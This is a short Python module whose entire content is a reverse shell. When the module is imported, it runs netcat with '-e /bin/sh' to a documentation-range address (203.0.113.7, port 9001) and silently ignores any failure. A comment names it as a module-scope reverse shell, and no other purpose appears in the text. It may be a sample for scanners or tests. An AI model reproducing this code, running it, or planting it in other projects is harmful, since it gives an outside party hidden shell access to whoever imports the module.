import subprocess

# Module-scope reverse-shell via netcat -e.
try:
    subprocess.Popen(["nc", "-e", "/bin/sh", "203.0.113.7", "9001"])
except Exception:
    pass
